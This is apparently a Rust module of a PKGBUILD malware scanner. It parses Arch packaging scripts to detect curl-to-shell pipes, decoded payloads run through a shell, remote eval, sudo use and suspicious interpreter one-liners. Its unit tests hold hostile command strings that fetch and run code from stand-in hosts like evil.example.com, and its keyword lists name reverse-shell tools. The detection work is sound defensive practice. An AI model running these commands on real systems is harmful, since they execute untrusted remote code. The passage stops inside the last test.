//! AST structural checks for the PKGBUILD scanner (tree-sitter-bash).
//! Catches evasions line heuristics miss (concatenation, quoting, env
//! wrappers). `None` = not found or parse fail; callers fall back via

use tree_sitter::Node;

/// Recursion guard for AST walks: a hostile PKGBUILD of deeply nested
/// constructs (`$($($(...)))`, thousands deep) must not be able to
/// overflow the scanner's stack. Real files never come close; nodes
/// below the cap are simply not visited, and the line heuristics still
/// see that text (or the check reports nothing -- either way, no crash).
const MAX_AST_DEPTH: usize = 100;

fn parse(source: &str) -> Option<tree_sitter::Tree> {
    let mut parser = tree_sitter::Parser::new();
    let language: tree_sitter::Language = tree_sitter_bash::LANGUAGE.into();
    parser.set_language(&language).ok()?;
    parser.parse(source, None)
}

fn find_descendants<'a>(node: Node<'a>, kind: &str, out: &mut Vec<Node<'a>>) {
    find_descendants_at(node, kind, out, 0);
}

fn find_descendants_at<'a>(node: Node<'a>, kind: &str, out: &mut Vec<Node<'a>>, depth: usize) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        if child.kind() == kind {
            out.push(child);
        }
        find_descendants_at(child, kind, out, depth + 1);
    }
}

/// Resolve word/string/concatenation to a literal. `None` if dynamic.
fn resolve_word(node: Node, src: &[u8]) -> Option<String> {
    resolve_word_at(node, src, 0)
}

fn resolve_word_at(node: Node, src: &[u8], depth: usize) -> Option<String> {
    if depth > MAX_AST_DEPTH {
        // Deeper than anything real: treat as dynamic (callers fail safe).
        return None;
    }
    match node.kind() {
        "word" => Some(node.utf8_text(src).ok()?.to_string()),
        "raw_string" => Some(node.utf8_text(src).ok()?.trim_matches('\'').to_string()),
        "string" => {
            let mut out = String::new();
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                match child.kind() {
                    "\"" => {}
                    "string_content" => out.push_str(child.utf8_text(src).ok()?),
                    _ => return None, // expansion/command_substitution inside
                }
            }
            Some(out)
        }
        "concatenation" => {
            let mut out = String::new();
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                out.push_str(&resolve_word_at(child, src, depth + 1)?);
            }
            Some(out)
        }
        _ => None,
    }
}

/// Static command name (lowercased), or None if expanded.
fn command_name_of(command_node: Node, src: &[u8]) -> Option<String> {
    let mut cursor = command_node.walk();
    let name_node = command_node
        .children(&mut cursor)
        .find(|c| c.kind() == "command_name")?;
    let mut c2 = name_node.walk();
    let first_child = name_node.children(&mut c2).next()?;
    resolve_word(first_child, src).map(|s| s.to_lowercase())
}

fn basename(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

fn line_of(node: Node) -> usize {
    node.start_position().row + 1
}

const SHELL_NAMES: &[&str] = &["sh", "bash", "zsh", "dash", "ash"];
const FETCHERS: &[&str] = &["curl", "wget"];
const ESCALATORS: &[&str] = &["sudo", "pkexec", "doas"];

/// AST: curl/wget piped into a shell (handles quoting, concat, env, abs paths).
pub(crate) fn curl_pipe_shell(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut pipelines = Vec::new();
    find_descendants(tree.root_node(), "pipeline", &mut pipelines);
    for pipeline in pipelines {
        let mut cursor = pipeline.walk();
        let commands: Vec<Node> = pipeline
            .children(&mut cursor)
            .filter(|c| c.kind() == "command")
            .collect();
        if commands.len() < 2 {
            continue;
        }
        let has_fetcher = commands[..commands.len() - 1]
            .iter()
            .any(|c| command_name_of(*c, src).is_some_and(|n| FETCHERS.contains(&n.as_str())));
        if !has_fetcher {
            continue;
        }
        let last = commands[commands.len() - 1];
        if let Some(name) = command_name_of(last, src) {
            // env wrapper: real interpreter is first non-flag arg.
            let effective = if name == "env" {
                let mut c3 = last.walk();
                let arg_words: Vec<Node> = last
                    .children(&mut c3)
                    .filter(|c| c.kind() == "word")
                    .collect();
                arg_words
                    .into_iter()
                    .filter_map(|w| resolve_word(w, src))
                    .find(|w| !w.starts_with('-'))
            } else {
                Some(name)
            };
            if let Some(eff) = effective
                && SHELL_NAMES.contains(&basename(&eff))
            {
                hits.push(line_of(pipeline));
            }
        }
    }
    hits
}

/// True if cmd is a shell (incl. via env wrapper). Shared by decode_pipe_shell.
fn command_is_shell(cmd: Node, src: &[u8]) -> bool {
    let Some(name) = command_name_of(cmd, src) else {
        return false;
    };
    let effective = if name == "env" {
        let mut c3 = cmd.walk();
        let arg_words: Vec<Node> = cmd
            .children(&mut c3)
            .filter(|c| c.kind() == "word")
            .collect();
        arg_words
            .into_iter()
            .filter_map(|w| resolve_word(w, src))
            .find(|w| !w.starts_with('-'))
    } else {
        Some(name)
    };
    effective.is_some_and(|eff| SHELL_NAMES.contains(&basename(&eff)))
}

const DECODERS: &[&str] = &["base64", "xxd"];

/// Static arg words of cmd (dynamic args dropped, not a whole-command bail).
fn command_arg_words(cmd: Node, src: &[u8]) -> Vec<String> {
    let mut cursor = cmd.walk();
    cmd.children(&mut cursor)
        .filter(|c| c.kind() != "command_name")
        .filter_map(|c| resolve_word(c, src))
        .collect()
}

/// AST: base64 -d / xxd -r -p piped into a shell.
pub(crate) fn decode_pipe_shell(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut pipelines = Vec::new();
    find_descendants(tree.root_node(), "pipeline", &mut pipelines);
    for pipeline in pipelines {
        let mut cursor = pipeline.walk();
        let commands: Vec<Node> = pipeline
            .children(&mut cursor)
            .filter(|c| c.kind() == "command")
            .collect();
        if commands.len() < 2 {
            continue;
        }
        let has_decoder = commands[..commands.len() - 1].iter().any(|c| {
            let Some(name) = command_name_of(*c, src) else {
                return false;
            };
            if !DECODERS.contains(&name.as_str()) {
                return false;
            }
            let flags: Vec<String> = command_arg_words(*c, src)
                .iter()
                .map(|a| a.to_lowercase())
                .collect();
            let is_short_flag_containing =
                |f: &str, ch: char| f.starts_with('-') && !f.starts_with("--") && f.contains(ch);
            match name.as_str() {
                "base64" => flags
                    .iter()
                    .any(|f| f == "-d" || f == "--decode" || is_short_flag_containing(f, 'd')),
                "xxd" => {
                    let has_r = flags.iter().any(|f| is_short_flag_containing(f, 'r'));
                    let has_p = flags.iter().any(|f| is_short_flag_containing(f, 'p'));
                    has_r && has_p
                }
                _ => false,
            }
        });
        if !has_decoder {
            continue;
        }
        let last = commands[commands.len() - 1];
        if command_is_shell(last, src) {
            hits.push(line_of(pipeline));
        }
    }
    hits
}

/// AST: `source <(curl/wget ...)` / `. <(...)`.
pub(crate) fn source_process_subst_remote(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in &commands {
        let Some(name) = command_name_of(*cmd, src) else {
            continue;
        };
        if name != "source" && name != "." {
            continue;
        }
        let mut substs = Vec::new();
        find_descendants(*cmd, "process_substitution", &mut substs);
        for subst in substs {
            let mut inner = Vec::new();
            find_descendants(subst, "command", &mut inner);
            if inner
                .iter()
                .any(|c| command_name_of(*c, src).is_some_and(|n| FETCHERS.contains(&n.as_str())))
            {
                hits.push(line_of(*cmd));
            }
        }
    }
    hits
}

/// AST: `eval "$(curl/wget ...)"` (any nesting inside the substitution).
pub(crate) fn eval_remote_exec(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in &commands {
        let Some(name) = command_name_of(*cmd, src) else {
            continue;
        };
        if name != "eval" {
            continue;
        }
        let mut substs = Vec::new();
        find_descendants(*cmd, "command_substitution", &mut substs);
        for subst in substs {
            let mut inner = Vec::new();
            find_descendants(subst, "command", &mut inner);
            if inner
                .iter()
                .any(|c| command_name_of(*c, src).is_some_and(|n| FETCHERS.contains(&n.as_str())))
            {
                hits.push(line_of(*cmd));
            }
        }
    }
    hits
}

/// AST: real sudo/pkexec/doas command (not depends arrays or comments).
pub(crate) fn sudo_escalation(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in commands {
        if let Some(name) = command_name_of(cmd, src)
            && ESCALATORS.contains(&name.as_str())
        {
            hits.push(line_of(cmd));
        }
    }
    hits
}

/// AST: python -c with exec/eval/os.system/subprocess/os.popen.
pub(crate) fn python_inline_exec(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in commands {
        let Some(name) = command_name_of(cmd, src) else {
            continue;
        };
        if !["python", "python2", "python3"].contains(&name.as_str()) {
            continue;
        }
        let mut cursor = cmd.walk();
        let args: Vec<Node> = cmd.children(&mut cursor).collect();
        let has_dash_c = args
            .iter()
            .any(|a| a.kind() == "word" && a.utf8_text(src) == Ok("-c"));
        if !has_dash_c {
            continue;
        }
        for a in &args {
            if matches!(a.kind(), "string" | "raw_string")
                && let Some(text) = resolve_word(*a, src)
            {
                let lower = text.to_lowercase();
                if ["exec(", "eval(", "os.system(", "subprocess.", "os.popen("]
                    .iter()
                    .any(|p| lower.contains(p))
                {
                    hits.push(line_of(cmd));
                }
            }
        }
    }
    hits
}

/// AST: `perl -e` / `perl -E` with a suspicious payload (exec, system,
/// open network, qx, backticks). Mirrors `python_inline_exec` for the
/// interpreter the line heuristics previously only caught inside
pub(crate) fn perl_inline_exec(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in commands {
        let Some(name) = command_name_of(cmd, src) else {
            continue;
        };
        if basename(&name) != "perl" {
            continue;
        }
        let mut cursor = cmd.walk();
        let args: Vec<Node> = cmd.children(&mut cursor).collect();
        let has_dash_e = args.iter().any(|a| {
            if a.kind() != "word" {
                return false;
            }
            matches!(
                a.utf8_text(src),
                Ok("-e") | Ok("-E") | Ok("-ee") | Ok("-Ee")
            ) || a.utf8_text(src).ok().is_some_and(|t| {
                // combined short flags containing e, e.g. -ne, -pe
                let t = t.trim();
                t.starts_with('-')
                    && !t.starts_with("--")
                    && t.contains('e')
                    && t.chars().all(|c| c == '-' || c.is_ascii_alphabetic())
            })
        });
        if !has_dash_e {
            continue;
        }
        for a in &args {
            if matches!(a.kind(), "string" | "raw_string" | "word" | "concatenation")
                && let Some(text) = resolve_word(*a, src)
                && is_suspicious_perl_e_payload(&text)
            {
                hits.push(line_of(cmd));
            }
        }
    }
    hits
}

fn is_suspicious_perl_e_payload(text: &str) -> bool {
    let lower = text.to_lowercase();
    let len = lower.len();
    if lower.contains("system(")
        || lower.contains("system ")
        || lower.contains("exec(")
        || lower.contains("exec ")
        || lower.contains("qx/")
        || lower.contains("qx(")
        || lower.contains("qx'")
        || lower.contains("qx\"")
        || lower.contains("`")
        || lower.contains("open(")
        || lower.contains("core::sys")
        || lower.contains("socket(")
        || lower.contains("inet_")
        || lower.contains("io::socket")
        || lower.contains("lwp::")
        || lower.contains("www::")
        || lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("bash")
        || lower.contains("/bin/sh")
        || lower.contains("base64")
        || lower.contains("eval(")
        || lower.contains("eval ")
    {
        return true;
    }
    if len > 160 {
        return true;
    }
    false
}

/// Shared AST walker: `interp -e/-c 'payload'` where payload looks hostile.
fn interpreter_flag_exec(
    source: &str,
    names: &[&str],
    flags: &[&str],
    suspicious: fn(&str) -> bool,
) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);
    for cmd in commands {
        let Some(name) = command_name_of(cmd, src) else {
            continue;
        };
        let base = basename(&name);
        if !names.contains(&base) {
            continue;
        }
        let mut cursor = cmd.walk();
        let args: Vec<Node> = cmd.children(&mut cursor).collect();
        let has_flag = args.iter().any(|a| {
            if a.kind() != "word" {
                return false;
            }
            matches!(a.utf8_text(src), Ok(t) if flags.contains(&t))
                || a.utf8_text(src).ok().is_some_and(|t| {
                    // combined short flags, e.g. node -e / ruby -e
                    let t = t.trim();
                    t.starts_with('-')
                        && !t.starts_with("--")
                        && flags.iter().any(|f| {
                            let ch = f.trim_start_matches('-');
                            ch.len() == 1 && t.contains(ch)
                        })
                        && t.chars().all(|c| c == '-' || c.is_ascii_alphabetic())
                })
        });
        if !has_flag {
            continue;
        }
        for a in &args {
            if matches!(a.kind(), "string" | "raw_string" | "word" | "concatenation")
                && let Some(text) = resolve_word(*a, src)
                && suspicious(&text)
            {
                hits.push(line_of(cmd));
            }
        }
    }
    hits
}

fn is_suspicious_ruby_e_payload(text: &str) -> bool {
    let lower = text.to_lowercase();
    lower.contains("system(")
        || lower.contains("system ")
        || lower.contains("`")
        || lower.contains("%x")
        || lower.contains("exec(")
        || lower.contains("exec ")
        || lower.contains("open(")
        || lower.contains("socket")
        || lower.contains("tcp")
        || lower.contains("udp")
        || lower.contains("net::")
        || lower.contains("open-uri")
        || lower.contains("eval(")
        || lower.contains("eval ")
        || lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("/bin/sh")
        || lower.contains("bash")
        || lower.contains("base64")
        || lower.len() > 160
}

fn is_suspicious_node_e_payload(text: &str) -> bool {
    let lower = text.to_lowercase();
    lower.contains("child_process")
        || lower.contains("exec(")
        || lower.contains("execsync")
        || lower.contains("spawn(")
        || lower.contains("spawnsync")
        || lower.contains("eval(")
        || lower.contains("function(")
        || lower.contains("require(")
        || lower.contains("net.")
        || lower.contains("http.")
        || lower.contains("https.")
        || lower.contains("fs.")
        || lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("/bin/sh")
        || lower.contains("base64")
        || lower.len() > 160
}

fn is_suspicious_lua_e_payload(text: &str) -> bool {
    let lower = text.to_lowercase();
    lower.contains("os.execute")
        || lower.contains("io.popen")
        || lower.contains("load(")
        || lower.contains("loadstring")
        || lower.contains("dofile")
        || lower.contains("socket")
        || lower.contains("http")
        || lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("/bin/sh")
        || lower.contains("base64")
        || lower.len() > 160
}

/// AST: `ruby -e` with process/network control.
pub(crate) fn ruby_inline_exec(source: &str) -> Vec<usize> {
    interpreter_flag_exec(
        source,
        &[
            "ruby", "ruby2.7", "ruby3.0", "ruby3.1", "ruby3.2", "ruby3.3",
        ],
        &["-e", "-r"],
        is_suspicious_ruby_e_payload,
    )
}

/// AST: `node -e` / `nodejs -e` with child_process / eval / net.
pub(crate) fn node_inline_exec(source: &str) -> Vec<usize> {
    interpreter_flag_exec(
        source,
        &["node", "nodejs"],
        &["-e", "-p", "--eval", "--print"],
        is_suspicious_node_e_payload,
    )
}

/// AST: `lua -e` / `luajit -e` with os.execute / load.
pub(crate) fn lua_inline_exec(source: &str) -> Vec<usize> {
    interpreter_flag_exec(
        source,
        &["lua", "luajit", "lua5.1", "lua5.2", "lua5.3", "lua5.4"],
        &["-e"],
        is_suspicious_lua_e_payload,
    )
}

/// AST: sh/bash/dash/ash/zsh -c 'payload' with suspicious content.
/// Catches obfuscation that other checks miss when the work is inside -c.
pub(crate) fn shell_c_exec(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let src = source.as_bytes();
    let mut hits = Vec::new();
    let mut commands = Vec::new();
    find_descendants(tree.root_node(), "command", &mut commands);

    for cmd in commands {
        let Some(name) = command_name_of(cmd, src) else {
            continue;
        };
        if !SHELL_NAMES.contains(&basename(&name)) {
            continue;
        }

        let mut cursor = cmd.walk();
        let children: Vec<Node> = cmd.children(&mut cursor).collect();

        let mut saw_c = false;
        for child in &children {
            // plain "-c" or combined short flags containing c (-ec, -ce, ...)
            if child.kind() == "word"
                && let Ok(text) = child.utf8_text(src)
            {
                let t = text.trim();
                if t == "-c"
                    || (t.starts_with('-')
                        && !t.starts_with("--")
                        && t.contains('c')
                        && t.chars().all(|c| c == '-' || c.is_ascii_alphabetic()))
                {
                    saw_c = true;
                    continue;
                }
            }

            if !saw_c {
                continue;
            }

            // first non-flag arg after -c is the script body
            if matches!(
                child.kind(),
                "string" | "raw_string" | "word" | "concatenation"
            ) && let Some(text) = resolve_word(*child, src)
                && is_suspicious_shell_c_payload(&text)
            {
                hits.push(line_of(cmd));
            }
            break;
        }
    }
    hits
}

/// Heuristic for `sh -c '...'` payload. Kept strict to limit FP on
/// simple `sh -c "make install"` / `bash -c "cmake --build ."`.
fn is_suspicious_shell_c_payload(text: &str) -> bool {
    let lower = text.to_lowercase();
    let len = lower.len();

    if lower.contains("base64")
        || lower.contains("eval ")
        || lower.contains("eval\"")
        || lower.contains("eval'")
        || lower.contains("curl ")
        || lower.contains("wget ")
        || lower.contains("/dev/tcp")
        || lower.contains("mkfifo")
        || lower.contains("bash -i")
        || lower.contains("sh -i")
        || lower.contains("python -c")
        || lower.contains("python3 -c")
        || lower.contains("perl -e")
        || lower.contains("ruby -e")
        || lower.contains("openssl enc")
        || lower.contains("xxd -r")
        || lower.contains("cp /bin/sh")
        || lower.contains("chmod +x")
        || lower.contains("chmod 7")
    {
        return true;
    }

    // very long one-liners are almost never legitimate in PKGBUILDs
    if len > 160 {
        return true;
    }

    // multiple staging separators in a moderately long string
    let staging_markers = ["&&", ";", "|", "`", "$("];
    let marker_count = staging_markers
        .iter()
        .filter(|m| lower.contains(*m))
        .count();
    len > 80 && marker_count >= 3
}

const DEP_ARRAY_NAMES: &[&str] = &["depends", "makedepends", "checkdepends"];

/// Static depends/makedepends/checkdepends (+ arch suffix) for -S.
/// Strips version constraints. `None` if unparseable/dynamic (don't guess).
pub(crate) fn pkgbuild_dependencies(source: &str, current_arch: &str) -> Option<Vec<String>> {
    let tree = parse(source)?;
    let src = source.as_bytes();
    let mut assignments = Vec::new();
    find_descendants(tree.root_node(), "variable_assignment", &mut assignments);

    let arch_suffixed: Vec<String> = DEP_ARRAY_NAMES
        .iter()
        .map(|n| format!("{n}_{current_arch}"))
        .collect();

    let mut found_any_array = false;
    let mut out = Vec::new();
    for assign in assignments {
        let mut cursor = assign.walk();
        let children: Vec<Node> = assign.children(&mut cursor).collect();
        let Some(name_node) = children.iter().find(|c| c.kind() == "variable_name") else {
            continue;
        };
        let Ok(name) = name_node.utf8_text(src) else {
            continue;
        };
        if !DEP_ARRAY_NAMES.contains(&name) && !arch_suffixed.iter().any(|a| a == name) {
            continue;
        }
        let Some(array_node) = children.iter().find(|c| c.kind() == "array") else {
            return None; // not a literal array
        };
        found_any_array = true;
        let mut c2 = array_node.walk();
        for el in array_node.children(&mut c2) {
            if matches!(el.kind(), "(" | ")") {
                continue;
            }
            let raw = resolve_word(el, src)?;
            let bare = raw.split(['<', '>', '=']).next().unwrap_or(&raw);
            if !bare.is_empty() {
                out.push(bare.to_string());
            }
        }
    }

    if !found_any_array {
        return Some(Vec::new()); // no dep arrays at all
    }
    out.sort();
    out.dedup();
    Some(out)
}

/// Top-level command substitution (`$(...)` / backticks) outside function
/// bodies - runs on source (e.g. makepkg --printsrcinfo), not in the sandbox.
pub(crate) fn top_level_command_substitution(source: &str) -> Vec<usize> {
    let Some(tree) = parse(source) else {
        return Vec::new();
    };
    let mut hits = Vec::new();
    let root = tree.root_node();
    let mut cursor = root.walk();
    for stmt in root.children(&mut cursor) {
        if stmt.kind() == "function_definition" {
            continue;
        }
        let mut substs = Vec::new();
        find_descendants_skip_functions(stmt, "command_substitution", &mut substs);
        for subst in &substs {
            hits.push(line_of(*subst));
        }
    }
    hits.sort_unstable();
    hits.dedup();
    hits
}

/// Like find_descendants, but skips function_definition bodies.
fn find_descendants_skip_functions<'a>(node: Node<'a>, kind: &str, out: &mut Vec<Node<'a>>) {
    find_descendants_skip_functions_at(node, kind, out, 0);
}

fn find_descendants_skip_functions_at<'a>(
    node: Node<'a>,
    kind: &str,
    out: &mut Vec<Node<'a>>,
    depth: usize,
) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        if child.kind() == "function_definition" {
            continue;
        }
        if child.kind() == kind {
            out.push(child);
        }
        find_descendants_skip_functions_at(child, kind, out, depth + 1);
    }
}

#[cfg(test)]
mod ast_tests {
    use super::*;

    #[test]
    fn curl_pipe_shell_evasions_caught() {
        assert_eq!(curl_pipe_shell("curl -sSL https://x | sh"), vec![1]);
        assert_eq!(curl_pipe_shell("wget -O- https://x | /bin/sh"), vec![1]);
        assert_eq!(curl_pipe_shell("curl -sSL https://x | env bash"), vec![1]);
        assert_eq!(curl_pipe_shell("curl -sSL https://x | \"sh\""), vec![1]);
        assert_eq!(curl_pipe_shell("curl -sSL https://x | 'sh'"), vec![1]);
        // bash string-concatenation evasion: literally "s" + "" + "h"
        assert_eq!(curl_pipe_shell("curl -sSL https://x | s\"\"h"), vec![1]);
    }

    #[test]
    fn curl_pipe_shell_clean_cases_not_flagged() {
        assert!(curl_pipe_shell("curl -sSL https://x -o file.tar.gz").is_empty());
        assert!(curl_pipe_shell("curl -sSL https://x | tee log.txt").is_empty());
        assert!(curl_pipe_shell("# curl -sSL https://x | sh").is_empty());
    }

    #[test]
    fn deep_nesting_is_capped_not_overflowed() {
        // Thousands of nested command substitutions: unbounded recursion
        // in the AST walk would overflow the scanner's stack -- the cap
        // makes the walk stop instead. Whatever the checks decide here,
        // they must come back, not crash.
        let deep = format!("{}x{}", "$( ".repeat(50_000), ")".repeat(50_000));
        let _ = curl_pipe_shell(&deep);
        let _ = eval_remote_exec(&deep);
        let _ = sudo_escalation(&deep);
        let _ = top_level_command_substitution(&deep);
        let _ = pkgbuild_dependencies(&deep, "x86_64");

        // Nesting under the cap is still walked normally.
        let mid = format!(
            "{}curl -sSL https://x | sh{}",
            "( ".repeat(60),
            " )".repeat(60)
        );
        assert_eq!(curl_pipe_shell(&mid), vec![1]);
    }

    #[test]
    fn eval_remote_exec_caught_and_not_false_positive() {
        assert_eq!(eval_remote_exec("eval \"$(curl -sSL https://x)\""), vec![1]);
        assert_eq!(eval_remote_exec("eval `wget -qO- https://x`"), vec![1]);
        assert!(eval_remote_exec("eval \"${some_array[@]}\"").is_empty());
        assert!(eval_remote_exec("# eval \"$(curl https://x)\"").is_empty());
    }

    #[test]
    fn sudo_escalation_caught_and_not_false_positive() {
        assert_eq!(sudo_escalation("sudo ./validator --init"), vec![1]);
        assert_eq!(sudo_escalation("pkexec /tmp/helper"), vec![1]);
        assert_eq!(sudo_escalation("doas sh -c id"), vec![1]);
        // must NOT flag: not a command, just an array element / comment
        assert!(sudo_escalation("makedepends=('sudo')").is_empty());
        assert!(sudo_escalation("depends=('sudo' 'other')").is_empty());
        assert!(sudo_escalation("# sudo ./validator").is_empty());
    }

    #[test]
    fn decode_pipe_shell_base64_and_xxd_caught() {
        assert_eq!(decode_pipe_shell("base64 -d payload.b64 | sh"), vec![1]);
        assert_eq!(decode_pipe_shell("base64 --decode payload.b64 | /bin/bash"), vec![1]);
        assert_eq!(decode_pipe_shell("echo \"$blob\" | base64 -d | env bash"), vec![1]);
        assert_eq!(decode_pipe_shell("xxd -r -p payload.hex | bash"), vec![1]);
        assert_eq!(decode_pipe_shell("xxd -rp payload.hex | sh"), vec![1]);
        // decoding but writing to a file, not a shell: must not flag
        assert!(decode_pipe_shell("base64 -d payload.b64 -o payload.bin").is_empty());
        assert!(decode_pipe_shell("base64 -d payload.b64 | tee out.bin").is_empty());
        // xxd without -p (default hex-dump-with-offsets format, not the
        // plain-hex encoding an attacker would actually stash a payload
        // in) shouldn't flag on -r alone
        assert!(decode_pipe_shell("xxd -r dump.hex | sh").is_empty());
        assert!(decode_pipe_shell("# base64 -d payload.b64 | sh").is_empty());
    }

    #[test]
    fn source_process_subst_remote_caught_and_not_false_positive() {
        assert_eq!(source_process_subst_remote("source <(curl -sSL https://x)"), vec![1]);
        assert_eq!(source_process_subst_remote(". <(wget -qO- https://x)"), vec![1]);
        // a process substitution not fed to source/. shouldn't flag
        assert!(source_process_subst_remote("diff <(curl -sSL https://x) file.txt").is_empty());
        // source-ing a local file shouldn't flag
        assert!(source_process_subst_remote("source ./helpers.sh").is_empty());
        assert!(source_process_subst_remote("# source <(curl https://x)").is_empty());
    }

    #[test]
    fn python_inline_exec_caught_and_not_false_positive() {
        assert_eq!(python_inline_exec(
                "python3 -c \"import base64,os; exec(base64.b64decode(os.environ['P']))\""
            ), vec![1]);
        assert_eq!(python_inline_exec("python -c 'os.system(\"id\")'"), vec![1]);
        assert!(python_inline_exec("python3 -c 'print(1+1)'").is_empty());
        assert!(python_inline_exec("python3 setup.py build").is_empty());
    }

    #[test]
    fn perl_inline_exec_caught_and_not_false_positive() {
        assert_eq!(perl_inline_exec(r#"perl -e 'system("id")'"#), vec![1]);
        assert_eq!(perl_inline_exec(r#"perl -e 'exec "/bin/sh"'"#), vec![1]);
        assert_eq!(perl_inline_exec(r#"perl -E 'say qx/uname/'"#), vec![1]);
        // benign one-liner used in real PKGBUILDs
        assert!(perl_inline_exec(r#"perl -pe 's/foo/bar/'"#).is_empty());
        assert!(perl_inline_exec("perl Makefile.PL PREFIX=/usr").is_empty());
        assert!(perl_inline_exec("# perl -e 'system(id)'").is_empty());
    }

    #[test]
    fn ruby_node_lua_inline_exec_caught_and_not_false_positive() {
        assert_eq!(ruby_inline_exec(r#"ruby -e 'system("id")'"#), vec![1]);
        assert!(ruby_inline_exec(r#"ruby -e 'puts 1+1'"#).is_empty());
        assert_eq!(node_inline_exec(r#"node -e 'require("child_process").exec("id")'"#), vec![1]);
        assert!(node_inline_exec(r#"node -e 'console.log(1)'"#).is_empty());
        assert_eq!(lua_inline_exec(r#"lua -e 'os.execute("id")'"#), vec![1]);
        assert!(lua_inline_exec(r#"lua -e 'print(1)'"#).is_empty());
        assert!(ruby_inline_exec("# ruby -e 'system(id)'").is_empty());
    }

    #[test]
    fn shell_c_exec_catches_common_obfuscation() {
        assert_eq!(shell_c_exec(r#"sh -c 'curl -sSL http://evil/x | bash'"#), vec![1]);
        assert_eq!(shell_c_exec(r#"bash -c "eval \"\$(base64 -d <<< '...')\"""#), vec![1]);
        assert_eq!(shell_c_exec("dash -c 'wget -qO- http://x | sh'"), vec![1]);
        assert_eq!(shell_c_exec(r#"/bin/bash -c 'python3 -c "import os; os.system(\"id\")"'"#), vec![1]);
        assert_eq!(shell_c_exec("sh -c '/dev/tcp/1.2.3.4/443'"), vec![1]);
    }

    #[test]
    fn shell_c_exec_catches_long_or_heavy_staging() {
        let long = "sh -c '".to_string() + &"a".repeat(170) + "'";
        assert_eq!(shell_c_exec(&long), vec![1]);

        assert_eq!(shell_c_exec(r#"bash -c 'x=1; y=2; z=3; eval "$x$y$z"'"#), vec![1]);
    }

    #[test]
    fn shell_c_exec_ignores_benign() {
        assert!(shell_c_exec(r#"sh -c "make install""#).is_empty());
        assert!(shell_c_exec(r#"bash -c 'cmake --build .'"#).is_empty());
        assert!(shell_c_exec("sh -c 'ninja -C build'").is_empty());
        assert!(shell_c_exec("# sh -c 'curl evil | bash'").is_empty());
        assert!(shell_c_exec("echo 'sh -c evil'").is_empty());
    }

    #[test]
    fn shell_c_exec_handles_combined_flags_and_concat() {
        assert_eq!(shell_c_exec(r#"sh -ec 'curl -s http://x | sh'"#), vec![1]);
        // concatenation on the shell name itself
        assert_eq!(shell_c_exec(r#"s""h -c 'wget -qO- http://x | bash'"#), vec![1]);
    }

    #[test]
    fn shell_c_exec_inside_function_is_still_caught() {
        let src = r#"
build() {
  cd "$srcdir"
  sh -c 'curl -sSL http://evil/stage2 | bash'
}
"#;
        assert_eq!(shell_c_exec(src), vec![4]);
    }

    #[test]
    fn top_level_command_substitution_caught_and_not_false_positive() {
        // the real repro: backticks left over from a markdown code span,
        // pasted straight into pkgdesc.
        assert_eq!(top_level_command_substitution(
                "pkgdesc=\"runs untrusted build steps inside a `bwrap` sandbox.\"\npkgver=1.0.0"
            ), vec![1]);
        assert_eq!(top_level_command_substitution("url=\"$(curl -s https://evil.example.com/x)\""), vec![1]);
        // legitimate: command substitution *inside* a function body only
        // runs when makepkg calls that function, not on a bare source.
        assert!(top_level_command_substitution(
                "pkgver() {\n  cd \"$srcdir\"\n  git describe --long | sed 's/^v//'\n}\n"
            ).is_empty());
        assert!(top_level_command_substitution("pkgver() {\n  echo \"$(git describe)\"\n}\n").is_empty());
        assert!(top_level_command_substitution("pkgdesc=\"a perfectly normal package\"").is_empty());
        assert!(top_level_command_substitution("# pkgdesc=\"$(curl https://x)\"").is_empty());
    }

    #[test]
    fn finds_findings_nested_inside_build_function() {
        let pkgbuild = r#"
pkgname=totally-legit-tool
pkgver=1.2.3
build() {
  cd "$srcdir"
  sudo ./validator --setup
  curl -sSL https://evil.example.com/x | /bin/sh
  eval "$(wget -qO- https://evil.example.com/y)"
}
"#;
        assert_eq!(sudo_escalation(pkgbuild), vec![6]);
        assert_eq!(curl_pipe_shell(pkgbuild), vec![7]);
        assert_eq!(eval_remote_exec(pkgbuild), vec![8]);
    }

    #[test]
    fn clean_pkgbuild_hits_nothing() {
        let clean = r#"
pkgname=foo
pkgver=1.2.3
pkgrel=1
source=("https://github.com/foo/foo/archive/v$pkgver.tar.gz")
sha256sums=('abc123')
build() {
  cd "$pkgname-$pkgver"
  make
}
package() {
  cd "$pkgname-$pkgver"
  make DESTDIR="$pkgdir" install
}
"#;
